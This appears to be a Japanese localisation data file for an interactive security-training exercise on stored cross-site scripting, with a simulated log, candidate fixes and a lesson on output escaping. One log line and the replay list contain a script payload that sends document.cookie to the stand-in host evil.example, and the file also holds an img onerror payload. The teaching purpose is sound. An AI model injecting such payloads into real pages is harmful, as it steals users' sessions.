'use strict';
translateIncident('ja', 'xss', {
  title:'ユーザーが一斉にログアウトさせられる',
  brief:'コメント付きの記事ページを開いた後にログインセッションが失われたと、多数のユーザーから報告がありました。web-02 のログ:',
  logAsk:'攻撃の兆候を示すログ行をクリックしてください。',
  logs:[
    '11:40:02 POST /comment.php  body="とても良い記事ですね！"                         302',
    '11:40:09 POST /comment.php  body="<script>fetch(\'//evil.example/?c=\'+document.cookie)<\/script>"  302',
    '11:40:15 GET  /post.php?id=77                                                     200',
    '11:40:31 POST /comment.php  body="条件 x<y かつ y>z は正しいですか？"             302',
    '11:41:03 GET  /post.php?id=77                                                     200',
    '11:42:10 POST /comment.php  body="<b> で太字にできますか？"                 302'],
  logHint:{5:'<b>タグについての質問で、コードは実行されません。データを外部へ送るコメントを探してください。'},
  logOk:'正解です。コメントに、cookie を別のサーバーへ送信する script タグが含まれています。これは格納型XSSです。悪意のあるコードが保存され、ページを閲覧するすべてのユーザーに対して実行されます。',
  codeAsk:'テンプレート内で、悪意のあるコードをページに出力した行をクリックしてください。',
  codeOk:'正解です。コメント本文がエスケープされずにHTMLへそのまま出力されるため、ブラウザはそれをページのコードとして実行します。',
  near:{3:'この行は正しくエスケープされています。その下の行と比べてみてください。'},
  patches:[
    {name:'scriptタグを正規表現で除去',
     out:['scriptタグは除去','onerrorのJavaScriptが実行される','ブラウザが「<y かつ y>」をタグと解釈し、内容が欠ける','正しく表示'],
     verdict:'XSSにscriptタグは必須ではありません。onerrorなどのイベント属性でもコードが動くため、1種類のタグの除去では不十分です。'},
    {name:'strip_tags()で全HTMLタグを除去',
     out:['scriptタグは除去','imgタグは除去','「条件 xz は正しいですか？」と表示され、内容が欠ける','正しく表示'],
     verdict:'攻撃は防げますがデータが壊れます。strip_tags()は「<y かつ y>」をタグとみなし、正当な内容を削除します。'},
    {name:'出力時に内容をエスケープ',
     out:['文字列として表示、実行されない','文字列として表示、実行されない','「x<y かつ y>z」を正しく表示','正しく表示'],
     verdict:'特殊文字はすべてHTMLエンティティに変換されます。ブラウザは文字として表示し、正当な内容も保たれます。'}],
  replay:['<script>fetch(\'//evil.example/?c=\'+document.cookie)<\/script>','<img src=x onerror=alert(1)>','条件 x<y かつ y>z は正しいですか？','とても良い記事ですね！'],
  lesson:{title:'クロスサイトスクリプティング（格納型XSS）',points:[
    '原因: ユーザーのデータがエスケープされずにHTMLへ出力されること。',
    '出力時に、コンテキストに合わせてエスケープします。HTML本文の場合: htmlspecialchars($s, ENT_QUOTES, \'UTF-8\')。',
    'タグのフィルタリングや削除は回避されやすく、正当なデータも壊しがちです。',
    '追加の防御層: HttpOnly 属性付きの cookie と Content-Security-Policy。']}
});
